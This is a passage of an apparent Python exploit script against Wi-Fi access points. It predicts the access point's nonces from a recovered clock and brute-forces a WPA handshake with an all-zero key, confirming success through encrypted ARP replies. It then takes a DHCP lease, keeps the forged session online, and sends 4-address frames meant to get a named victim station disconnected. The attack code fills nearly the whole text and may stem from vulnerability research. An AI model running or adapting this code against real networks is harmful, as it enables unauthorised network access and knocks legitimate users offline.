    """DHCPDISCOVER/REQUEST over the zero-key session; returns (lease dict or None, next 802.11 seq)."""
    xid = struct.unpack('>I', os.urandom(4))[0]
    ident = xid & 0xffff
    A.say('DHCP: discover xid %08x, unicast reply requested' % xid)
    offer = None
    for attempt in range(retries):
        seq = (seq + 1) & 0xfff
        entry['pn'] += 1
        payload = dhcp_packet(sta, xid, 1, hostname=hostname)
        air.send(dhcp_frame(air, sta, entry['tk'], payload, seq, entry['pn'], ident + attempt),
                 'DHCP discover (encrypted)')
        offer = dhcp_wait(air, sta, entry['tk'], xid, (2,), timeout)
        if offer is not None and any(offer['yiaddr']): break
        if offer is not None: A.say('DHCP: ignoring an offer with no address')
        offer = None
    if offer is None:
        A.say('DHCP: no offer. If the server insists on broadcast replies, they are encrypted with the GTK, '
              'which is not delivered on this path')
        return None, seq
    server = offer['server'] if offer['server'] and any(offer['server']) else offer['src_ip']
    A.say('DHCP: offer %s from %s' % (ip_str(offer['yiaddr']), ip_str(server)))

    answer = None
    for attempt in range(retries):
        seq = (seq + 1) & 0xfff
        entry['pn'] += 1
        payload = dhcp_packet(sta, xid, 3, requested_ip=offer['yiaddr'], server_id=server, hostname=hostname)
        air.send(dhcp_frame(air, sta, entry['tk'], payload, seq, entry['pn'], ident + attempt),
                 'DHCP request (encrypted)')
        answer = dhcp_wait(air, sta, entry['tk'], xid, (5, 6), timeout)
        if answer is not None: break
    if answer is None:
        A.say('DHCP: no ACK from %s' % ip_str(server))
        return None, seq
    if answer['type'] == 6:
        A.say('DHCP: server %s refused the requested address' % ip_str(server))
        return None, seq
    lease = dict(offer)
    for key, value in answer.items():
        if value is not None and value != []: lease[key] = value
    if not any(lease['yiaddr']): lease['yiaddr'] = offer['yiaddr']
    return lease, seq


def describe_dhcp_lease(lease):
    parts = ['DHCP: leased %s' % ip_str(lease['yiaddr'])]
    if lease.get('server'): parts.append('from %s' % ip_str(lease['server']))
    if lease.get('lease') is not None: parts.append('for %d s' % lease['lease'])
    if lease.get('subnet'): parts.append('mask %s' % ip_str(lease['subnet']))
    if lease.get('router'): parts.append('router %s' % ip_str(lease['router']))
    if lease.get('dns'): parts.append('DNS %s' % ', '.join(ip_str(x) for x in lease['dns']))
    return ', '.join(parts)


def hold_session(air, sta, entry, lease, gateway_ip, gateway_mac, seq, seconds, interval):
    """Keep the leased address active: source ARP/ICMP from it and answer the router's probes."""
    leased_ip = lease['yiaddr']
    ident = struct.unpack('>H', os.urandom(2))[0]
    icmp_seq = 0
    deadline = time.monotonic() + seconds
    next_tx = 0.0
    sent = answered = 0

    def send_plain(plain, dst_mac, what):
        nonlocal seq
        seq = (seq + 1) & 0xfff
        entry['pn'] += 1
        header = d.hdr(0x4108, air.bssid, sta, dst_mac, seq)
        air.send(header + C.ccmp_encrypt(entry['tk'], header, plain, pn=entry['pn']), what)

    A.say('HOLD: keeping %s online as %s via %s; Ctrl-C to stop' % (
        ip_str(leased_ip), ip_str(gateway_ip), d.macs(gateway_mac)))
    try:
        while True:
            now = time.monotonic()
            if now >= deadline: break
            if now >= next_tx:
                arp = d.arp_payload(sta, leased_ip, gateway_ip)
                send_plain(bytes.fromhex('aaaa03000000') + b'\x08\x06' + arp, gateway_mac,
                           'keepalive ARP (leased IP)')
                icmp_seq = (icmp_seq + 1) & 0xffff
                seq = (seq + 1) & 0xfff
                entry['pn'] += 1
                air.send(icmp_frame(air, sta, entry['tk'], gateway_mac, leased_ip, gateway_ip,
                                    seq, entry['pn'], ident, icmp_seq, PING_PAYLOAD),
                         'keepalive ICMP (leased IP)')
                sent += 2
                next_tx = now + interval

            wait = min(0.2, max(0.0, next_tx - time.monotonic()),
                       max(0.0, deadline - time.monotonic()))
            if wait <= 0: continue

            def pred(p):
                if p[4:10] != sta or p[10:16] != air.bssid: return None
                if p[0] & 0x0c != 0x08 or not p[1] & 0x40: return None
                plain = C.ccmp_decrypt(entry['tk'], p)
                if not plain: return None
                arp = parse_arp(plain)
                if arp and arp['op'] == 1 and arp['tpa'] == leased_ip:
                    return 'arp', arp
                icmp = parse_icmp(plain)
                if icmp and icmp['type'] == 8 and icmp['dst_ip'] == leased_ip:
                    return 'icmp', icmp, p[16:22]
                return None

            _, event, _ = air.wait_timed(pred, wait)
            if event is None: continue
            if event[0] == 'arp':
                arp = event[1]
                reply = arp_reply_payload(sta, leased_ip, arp['sha'], arp['spa'])
                send_plain(bytes.fromhex('aaaa03000000') + b'\x08\x06' + reply, arp['sha'],
                           'ARP reply (leased IP)')
            else:
                icmp, src_mac = event[1], event[2]
                reply = icmp_packet(leased_ip, icmp['src_ip'], icmp['ident'], icmp['seq'],
                                    icmp['payload'], reply=True)
                send_plain(bytes.fromhex('aaaa03000000') + b'\x08\x00' + reply, src_mac,
                           'ICMP echo reply (leased IP)')
            answered += 1
    except KeyboardInterrupt:
        A.say('HOLD: interrupted')
    A.say('HOLD: finished; %d keepalive frames sent, %d router probes answered' % (sent, answered))
    return seq


def four_address_frame(air, sta, tk, victim, seq, pn):
    """Protected 4-address QoS data frame: Address 1 = Address 3 = BSSID, Address 2 = this session, Address 4 = victim.

    The payload is four zero bytes under the local experimental EtherType 0x88b5, so no host acts on it."""
    plain = bytes.fromhex('aaaa03000000') + b'\x88\xb5' + bytes(4)
    header = (bytes.fromhex('88430000') + air.bssid + sta + air.bssid + struct.pack('<H', (seq & 0xfff) << 4)
              + victim + bytes(2))
    return header + C.ccmp_encrypt(tk, header, plain, pn=pn)


def four_address_test(air, sta, entry, victim, seq, count, gap, watch=6.0):
    """Send 4-address frames from the keyed session. Returns (deauth/disassoc frames to the victim, 4-address frames to us, seq)."""
    kicked = promoted = 0

    def pred(p):
        if p[10:16] != air.bssid: return None
        if p[4:10] == victim and d.reason_of(p) is not None: return 'kick', d.reason_of(p), p[0]
        if p[4:10] == sta and p[0] & 0x0c == 0x08 and p[1] & 0x03 == 0x03: return 'a4', None, None
        return None

    def watch_for(seconds):
        nonlocal kicked, promoted
        end = time.monotonic() + seconds
        while True:
            left = end - time.monotonic()
            if left <= 0: return
            _, event, _ = air.wait_timed(pred, left)
            if event is None: return
            if event[0] == 'kick':
                kicked += 1
                if kicked <= 3:
                    A.say('4-ADDRESS: access point -> victim: %s, reason %d' % (
                        'Deauthentication' if event[2] == 0xc0 else 'Disassociation', event[1]))
            else:
                promoted += 1
                if promoted == 1: A.say('4-ADDRESS: the access point now sends 4-address frames to this station')

    for i in range(count):
        seq = (seq + 1) & 0xfff
        entry['pn'] += 1
        air.send(four_address_frame(air, sta, entry['tk'], victim, seq, entry['pn']),
                 'protected 4-address QoS data frame %d/%d' % (i + 1, count))
        A.say('4-ADDRESS: frame %d/%d sent (Address 2 = this station, Address 4 = victim %s)' % (
            i + 1, count, d.macs(victim)))
        watch_for(gap)
    watch_for(watch)
    return kicked, promoted, seq


class ProbeTracker:
    """Match encrypted ARP replies against a sliding set of in-flight candidate keys."""
    def __init__(self, air, sta, sender_ip, target_ip, timeout):
        self.air, self.sta, self.sender_ip, self.target_ip, self.timeout = air, sta, sender_ip, target_ip, timeout
        self.pending = []
        self.protected = self.decrypt_attempts = self.valid_replies = self.expired = 0
        self.hit = None

    def add(self, tick, slip, tk):
        entry = dict(deadline=None, tick=tick, slip=slip, tk=tk, pn=0, expired=False)
        self.pending.append(entry)
        return entry

    def revive(self, entries):
        """Make candidates eligible again before they are probed again."""
        for entry in entries:
            if entry['expired']:
                entry['expired'] = False
                self.pending.append(entry)

    def mark_sent(self, entries):
        """Start expiry only after the candidate's probes have actually gone out."""
        deadline = time.monotonic() + self.timeout
        for entry in entries: entry['deadline'] = deadline

    def _expire(self):
        now = time.monotonic()
        keep = []
        for entry in self.pending:
            if entry['deadline'] is None or entry['deadline'] > now: keep.append(entry)
            else:
                self.expired += 1
                entry['expired'] = True
        self.pending = keep

    def poll(self, wait):
        self._expire()
        if not self.pending: return None

        def pred(p):
            if p[4:10] != self.sta or p[10:16] != self.air.bssid: return None
            if p[0] & 0x0c != 0x08 or not p[1] & 0x40: return None
            self.protected += 1
            for entry in self.pending:
                self.decrypt_attempts += 1
                plain = C.ccmp_decrypt(entry['tk'], p)
                if valid_arp_reply(plain, self.sender_ip, self.target_ip):
                    self.valid_replies += 1
                    self.hit = entry
                    return entry['tick'], entry['slip'], plain
            return None

        _, found, _ = self.air.wait_timed(pred, wait)
        self._expire()
        return found

    def stats(self):
        return dict(protected=self.protected, decrypt_attempts=self.decrypt_attempts,
                    valid_replies=self.valid_replies, expired=self.expired, pending=len(self.pending))

    def drain(self):
        if getattr(self.air, 'dry', False):
            self.pending = []
            return None
        self.pending = [entry for entry in self.pending if entry['deadline'] is not None]
        while self.pending:
            found = self.poll(0.01)
            if found is not None: return found
            self._expire()
        return None


def stats_delta(after, before):
    return {key: after.get(key, 0) - before.get(key, 0) for key in set(after) | set(before)}


def slip_offset_for(attempt, phase, phases):
    """Rollover tick to prioritise: 0, -1, +1, -2, +2, ... across the run."""
    index = (attempt - 1) * phases + phase
    if index == 0: return 0
    step = (index + 1) // 2
    return -step if index & 1 else step


def prepare_candidate(air, sta, r3, tick, slip, anonce, replay, sender_ip, target_ip, seq, probe_repeats):
    """One candidate's M2, M4 and repeated encrypted ARP probes, all bound to the same SNonce/PTK."""
    snonce = os.urandom(32)
    ptk = C.ptk_sha256(Z32, Z6, Z6, anonce, snonce)
    m2 = d.eapol_key(0x0108, replay.to_bytes(8, 'big'), snonce, r3)
    m2 = d.set_mic(m2, C.mic_aes_cmac(ptk[:16], m2))
    m4 = d.eapol_key(0x0308, (replay + 1).to_bytes(8, 'big'))
    m4 = d.set_mic(m4, C.mic_aes_cmac(ptk[:16], m4))
    seq = (seq + 1) & 0xfff
    f2 = d.data_to_ap(air.bssid, sta, air.bssid, 0x888e, m2, seq=seq)
    seq = (seq + 1) & 0xfff
    f4 = d.data_to_ap(air.bssid, sta, air.bssid, 0x888e, m4, seq=seq)
    probes = []
    for probe_no in range(probe_repeats):
        seq = (seq + 1) & 0xfff
        probes.append(probe_frame(air, sta, ptk[32:48], sender_ip, target_ip, seq, pn=probe_no + 1))
    return (tick, slip, f2, f4, probes, ptk), seq


def main(argv=None, parsed=None):
    p = A.base_parser(__doc__, sta_default=random_sta())
    add_args(p)
    a = p.parse_args(argv) if parsed is None else parsed
    if not a.dry_run and not a.arp: p.error('--arp SENDER_IP TARGET_IP is required for encrypted confirmation')
    if min(a.clock_window, a.predict_window) < 0:
        p.error('clock/predict windows must be non-negative')
    if min(a.retries, a.burst, a.max_candidates, a.pipeline, a.probe_repeats, a.start_repeats) < 1:
        p.error('retries, burst, max-candidates, pipeline, probe-repeats and start-repeats must be positive')
    if not 1 <= a.retry_phases <= 5: p.error('--retry-phases must be in 1..5 for this AP\'s five message-1 transmissions')
    if min(a.probe_timeout, a.poll_interval, a.retry_interval, a.dhcp_timeout) <= 0:
        p.error('probe timeout, poll interval, retry interval and DHCP timeout must be positive')
    if a.dhcp_retries < 1: p.error('--dhcp-retries must be positive')
    if a.four_address_count < 1 or a.four_address_gap <= 0:
        p.error('--four-address-count and --four-address-gap must be positive')
    victim = d.mac(a.four_address) if a.four_address else None
    if a.pipeline > 512 or a.pipeline * a.probe_repeats > 512:
        p.error('--pipeline and --pipeline * --probe-repeats must not exceed the injector limit of 512 frames')
    if min(a.m4_delay, a.probe_delay, a.start_settle, a.start_gap, a.phase_guard) < 0:
        p.error('delays must be non-negative')
    if a.hold < 0 or a.hold != a.hold:
        p.error('--hold must be non-negative, or inf to hold until Ctrl-C')
    if a.hold_interval <= 0 or a.hold_interval != a.hold_interval:
        p.error('--hold-interval must be positive')
    if a.hold and a.no_dhcp:
        p.error('--hold needs a DHCP lease; remove --no-dhcp')
    if not 2 <= a.inject_rate <= 108: p.error('--inject-rate must be in 2..108 (500 kbit/s units)')
    try:
        reprobe_lags = sorted({int(x) for x in a.reprobe.split(',') if x.strip()})
    except ValueError:
        p.error('--reprobe takes comma-separated group lags, for example 1,3')
    if any(lag < 1 for lag in reprobe_lags): p.error('--reprobe lags must be positive')
    if a.pipeline * max(len(reprobe_lags), max(reprobe_lags, default=0) + 1) > 512:
        p.error('--pipeline times the --reprobe groups must not exceed the injector limit of 512 frames')
    if a.clock_workers < 1: p.error('--clock-workers must be positive')
    if a.clock_max_tick is not None and a.clock_max_tick < 0: p.error('--clock-max-tick must be non-negative')
    a.start_mono = time.monotonic()
    air = A.Air(a); ssid = a.ssid.encode(); sta = d.mac(a.sta)
    if not a.dry_run:
        air.require_batch()
        A.say('injector: %s (multi-frame batches, %.1f Mbit/s)' % (a.inject, a.inject_rate / 2))
    clock_bssid = d.mac(a.clock_bssid) if a.clock_bssid else air.bssid
    clock_sta = d.mac(a.clock_sta)
    pair_primer = a.mixed_mode or a.wpa2
    primer_akms = [d.AKM_PSK, d.AKM_SAE] if pair_primer else d.AKM_SAE
    primer_what = 'association RSN{PSK,SAE, caps 0}' if pair_primer else 'association RSN{SAE, caps 0}'
    r2, r3 = d.rsn(primer_akms, 0), d.rsn(d.AKM_SAE, d.PMF_REQUIRED)
    sender_ip, target_ip = (ip_bytes(x) for x in a.arp) if a.arp else (bytes(4), bytes(4))
    hostname = a.dhcp_hostname.encode('utf-8', 'replace')
    if len(hostname) > 255: p.error('--dhcp-hostname must be at most 255 bytes in UTF-8')
    air.listen(clock_bssid)
    seq = 0x100
    try:
        if a.dry_run:
            A.say('1 authentication status', A.open_auth(air, sta, seq=5))
            A.say('2 %s:' % primer_what, A.associate(air, sta, ssid, r2, seq=6))
            A.say('3 association RSN{SAE, PMF} + WPS:', A.associate(air, sta, ssid, r3 + d.WSC_LONG, seq=7))
            tick, slip, anonce = candidate_list(Z6, 0, 0, not a.no_slip, 1, bits=a.jiffies_bits)[0]
            snonce = bytes(32); ptk = C.ptk_sha256(Z32, Z6, Z6, anonce, snonce)
            m2 = d.eapol_key(0x0108, b'\0' * 7 + b'\1', snonce, r3)
            m2 = d.set_mic(m2, C.mic_aes_cmac(ptk[:16], m2))
            m4 = d.eapol_key(0x0308, b'\0' * 7 + b'\2')
            m4 = d.set_mic(m4, C.mic_aes_cmac(ptk[:16], m4))
            air.send(d.eapol_start(air.bssid, sta), 'EAPOL-Start', bssid=air.bssid)
            frames = [d.data_to_ap(air.bssid, sta, air.bssid, 0x888e, m2, seq=9),
                      d.data_to_ap(air.bssid, sta, air.bssid, 0x888e, m4, seq=10),
                      probe_frame(air, sta, ptk[32:48], sender_ip, target_ip, 11, pn=1)]
            air.send_many(frames, 'candidate M2/M4/probe', gap_ms=max(1, int(round(a.probe_delay * 1000))))
            print('DRY-RUN candidate tick 0 slip %s; the live run recovers the clock before sending candidates' % slip)
            return 0

        correction = 0
        clock_source = 'uptime' if a.clock_uptime is not None else 'beacon TSF'
        if a.clock_timeout > 0:
            m1 = get_clock_m1(air, a, clock_bssid, clock_sta)
            if m1:
                k, m1_mono, m1_sta = m1
                centre = estimate_tick(air, clock_bssid, a, m1_mono)
                if centre is None: sys.exit('an M1 was seen, but there is no beacon/uptime clock to centre its search')
                search_count = OffsetTicks(centre, a.clock_window,
                                           None if a.no_clock_exhaustive else a.clock_max_tick,
                                           bits=a.jiffies_bits).count
                A.say('clock: ordinary M1 on %s for %s, ANonce %s; initial search %d ticks%s' % (
                    d.macs(clock_bssid), d.macs(m1_sta), k['nonce'].hex(), search_count,
                    '' if a.no_slip else ' plus one-slip candidates'))
                max_tick = None
                if not a.no_clock_exhaustive:
                    if a.clock_max_tick is not None:
                        max_tick = a.clock_max_tick
                    else:
                        latest = estimate_tick(air, clock_bssid, a, time.monotonic())
                        margin = max(a.clock_window, int(DEFAULT_SEARCH_MARGIN_SECONDS * a.hz))
                        max_tick = max(centre, latest if latest is not None else centre) + margin
                    max_tick = min(max_tick, (1 << a.jiffies_bits) - 1)
                found = find_clock(clock_bssid, k['nonce'], centre, a.clock_window, not a.no_slip,
                                   max_tick=max_tick, bits=a.jiffies_bits, workers=a.clock_workers)
                if found:
                    correction = found[0] - centre
                    clock_source = 'ordinary M1'
                    A.say('clock recovered: tick %d slip %s correction %+d ticks' % (found[0], found[1], correction))
                else:
                    A.say('clock: no GenRandom match in the searched tick range; using the coarse clock only')
            else:
                A.say('clock: no ordinary M1 seen; using the coarse clock only')
        if estimate_tick(air, air.bssid, a, time.monotonic()) is None:
            sys.exit('no clock source: provide --clock-uptime, receive beacons, or supply an ordinary M1')
        A.say('clock source: %s (prediction %s)' % (clock_source, 'no-slip only' if a.no_slip else 'no-slip + slip rounds'))

        attempt = total_sent = 0
        mask = (1 << a.jiffies_bits) - 1
        while attempt < a.retries and total_sent < a.max_candidates:
            attempt += 1
            air.send(d.deauth(air.bssid, sta), 'deauthentication (retry reset)'); time.sleep(0.05)
            a2, a3 = association_chain(air, sta, ssid, r2, r3, primer_what)
            if not a2 or a2[0] == 0:
                A.say('attempt %d: residue-leaving association was not refused (response %s); resetting' % (attempt, a2))
                continue
            if not a3 or a3[0] != 0:
                A.say('attempt %d: WPS-element association was not accepted' % attempt); continue

            if a.start_settle: time.sleep(a.start_settle)
            t0 = None
            for start_no in range(a.start_repeats):
                t0 = time.monotonic()
                air.send(d.eapol_start(air.bssid, sta),
                         'EAPOL-Start' if start_no == 0 else 'EAPOL-Start (repeat)')
                if start_no + 1 < a.start_repeats: time.sleep(a.start_gap)
            deauth_mark = air.deauth_mark(sta)
            centre = estimate_tick(air, air.bssid, a, t0 + a.start_delay)
            if centre is None: sys.exit('lost the beacon/uptime clock during the attempt')
            centre = (centre + correction) & mask
            tracker = ProbeTracker(air, sta, sender_ip, target_ip, a.probe_timeout)
            groups = []                             # tracker entries of every group sent in this attempt

            def reprobe(lags):
                """One more probe, with the next packet number, for the candidates of earlier groups.

                The AP works through the M2/M4 groups at a few milliseconds per frame and installs the pairwise
                key only after it has processed the matching message 4; probes that arrive before that are
                dropped. A candidate's first probes therefore often lose the race, and these later ones decide.
                """
                nonlocal seq
                entries = [entry for lag in lags if lag < len(groups) for entry in groups[-1 - lag]]
                if not entries: return
                frames = []
                for entry in entries:
                    seq = (seq + 1) & 0xfff
                    entry['pn'] += 1
                    frames.append(probe_frame(air, sta, entry['tk'], sender_ip, target_ip, seq, pn=entry['pn']))
                tracker.revive(entries)
                air.send_many(frames, 'CCMP ARP confirmation probe (re-send)', gap_ms=1)
                tracker.mark_sent(entries)
            found = None
            found_phase = None
            for phase in range(a.retry_phases):
                if total_sent >= a.max_candidates: break
                phase_target = t0 + phase * a.retry_interval + (a.phase_guard if phase else 0)
                now = time.monotonic()
                if now < phase_target: time.sleep(phase_target - now)
                phase_end = t0 + (phase + 1) * a.retry_interval
                if time.monotonic() >= phase_end - 0.01:
                    A.say('attempt %d phase %d: skipped; the previous phase overran its nonce window' % (attempt, phase))
                    continue

                phase_started = time.monotonic()
                phase_centre = (centre + int(round(phase * a.retry_interval * a.hz))) & mask
                slip_offset = slip_offset_for(attempt, phase, a.retry_phases)
                slip_tick = (phase_centre + slip_offset) & mask
                limit = min(a.burst, a.max_candidates - total_sent)
                candidates = candidate_list(Z6, phase_centre, a.predict_window, not a.no_slip,
                                            limit, bits=a.jiffies_bits, slip_tick=slip_tick)
                if not candidates:
                    A.say('candidate list exhausted'); break
                prepared = []
                for tick, slip, anonce in candidates:
                    candidate, seq = prepare_candidate(air, sta, r3, tick, slip, anonce, phase + 1,
                                                       sender_ip, target_ip, seq, a.probe_repeats)
                    prepared.append(candidate)
                no_slip = sum(1 for _, slip, _, _, _, _ in prepared if slip is None)
                A.say('attempt %d phase %d/%d: replay M2 %d M4 %d; tick centre %d; '
                      '%d candidates (%d no-slip, %d slip; first slip tick %d)' % (
                          attempt, phase + 1, a.retry_phases, phase + 1, phase + 2, phase_centre,
                          len(prepared), no_slip, len(prepared) - no_slip, slip_tick))

                stats_before = air.stats_snapshot()
                tracker_before = tracker.stats()
                sent_this_phase = 0
                deauth_seen = False
                for base in range(0, len(prepared), a.pipeline):
                    if time.monotonic() >= phase_end - 0.005:
                        A.say('attempt %d phase %d: stopping at the nonce boundary' % (attempt, phase + 1))
                        break
                    group = prepared[base:base + a.pipeline]
                    entries = [tracker.add(tick, slip, ptk[32:48]) for tick, slip, _, _, _, ptk in group]
                    air.send_many([item[2] for item in group], 'candidate message 2 burst', gap_ms=1)
                    if a.m4_delay: time.sleep(a.m4_delay)
                    air.send_many([item[3] for item in group], 'candidate message 4 burst', gap_ms=1)
                    if a.probe_delay: time.sleep(a.probe_delay)
                    probes = [probe for item in group for probe in item[4]]
                    air.send_many(probes, 'CCMP ARP confirmation probe', gap_ms=1)
                    for entry in entries: entry['pn'] = a.probe_repeats
                    tracker.mark_sent(entries)
                    groups.append(entries)
                    reprobe(reprobe_lags)
                    sent_this_phase += len(group)
                    total_sent += len(group)
                    found = tracker.poll(a.poll_interval)
                    if found is not None:
                        found_phase = phase
                        break
                    if air.deauth_mark(sta) != deauth_mark:
                        deauth_seen = True
                        break

                elapsed = time.monotonic() - phase_started
                delta = stats_delta(air.stats_snapshot(), stats_before)
                ts = tracker.stats()
                td = stats_delta(ts, tracker_before)
                A.say('attempt %d phase %d: sent %d/%d candidates in %.3f s; AP rx: %d EAPOL, '
                      '%d protected, %d deauth; tracker: %d protected, %d decrypts, %d expired, %d pending' % (
                          attempt, phase + 1, sent_this_phase, len(prepared), elapsed,
                          delta.get('rx_eapol', 0), delta.get('rx_protected', 0), delta.get('rx_deauth', 0),
                          td.get('protected', 0), td.get('decrypt_attempts', 0), td.get('expired', 0), ts['pending']))
                if found is not None: break
                if deauth_seen:
                    A.say('access point deauthenticated the station; stopping the attempt')
                    break

                if phase + 1 < a.retry_phases:
                    next_phase = t0 + (phase + 1) * a.retry_interval + a.phase_guard
                    while True:
                        if air.deauth_mark(sta) != deauth_mark:
                            deauth_seen = True
                            break
                        left = next_phase - time.monotonic()
                        if left <= 0: break
                        found = tracker.poll(min(left, max(a.poll_interval, 0.01)))
                        if found is not None:
                            found_phase = phase
                            break
                    if deauth_seen:
                        A.say('access point deauthenticated the station; stopping the attempt')
                        break
                else:
                    # Last phase: give the AP time to finish its queue, then probe the final groups again.
                    for _ in range(2):
                        found = tracker.poll(0.1)
                        if found is not None: break
                        reprobe(range(max(reprobe_lags, default=0) + 1))
                    if found is None: found = tracker.drain()
                    if found is not None: found_phase = phase
                if found is not None: break

            if found is not None:
                tick, slip, arp_plain = found
                print('RESULT: handshake COMPLETED with PMK = 0^32 and zero addresses; '
                      'candidate tick %d slip %s in nonce phase %d; encrypted ARP reply verified '
                      'without router access (clock: %s)' % (tick, slip, found_phase + 1, clock_source))
                if not a.no_ping and tracker.hit is not None:
                    replies, seq = ping_ap(air, sta, tracker.hit, arp_plain, sender_ip, target_ip, seq)
                    print('PING: %d of 3 encrypted ICMP echo requests to %s answered over the zero-key session%s' % (
                        replies, a.arp[1], '' if replies else ' (the ARP reply above remains the proof)'))
                if not a.no_dhcp and tracker.hit is not None:
                    lease, seq = dhcp_lease(air, sta, tracker.hit, seq, a.dhcp_timeout, a.dhcp_retries,
                                            hostname=hostname)
                    print(describe_dhcp_lease(lease) if lease is not None else
                          'DHCP: no lease obtained (the ARP/ICMP results above remain the proof)')
                    if victim is not None:
                        kicked, promoted, seq = four_address_test(air, sta, tracker.hit, victim, seq,
                                                                  a.four_address_count, a.four_address_gap)
                        print('4-ADDRESS: %d frame(s) sent from the zero-key session with Address 4 = %s; %s; %s' % (
                            a.four_address_count, d.macs(victim),
                            '%d deauthentication/disassociation frame(s) from the access point to the victim seen'
                            % kicked if kicked else 'no deauthentication towards the victim seen',
                            'the access point answered this station in 4-address format' if promoted else
                            'no 4-address frame from the access point to this station seen'))
                    if a.hold and lease is not None:
                        seq = hold_session(air, sta, tracker.hit, lease, target_ip, arp_plain[16:22],
                                           seq, a.hold, a.hold_interval)
                    elif a.hold:
                        print('HOLD: no lease, so the session cannot be kept online')
                return 0
        print('RESULT: not completed; no candidate produced a CCMP-valid encrypted ARP reply')
        if total_sent:
            print('RESULT DETAIL: M1 and M3 are not observable on this path. The air log therefore cannot '
                  'distinguish a handshake that never started, an ANonce/replay miss, and a confirmation-probe '
                  'failure. Protected AP frames alone do not prove M2 acceptance.')
        else:
            print('RESULT DETAIL: no candidate was transmitted; check association and nonce-phase timing.')
        return 1
    finally:
        if not a.dry_run:
            air.send(d.deauth(air.bssid, sta), 'deauthentication (clean-up)')
        air.close()


if __name__ == '__main__':
    sys.exit(main())
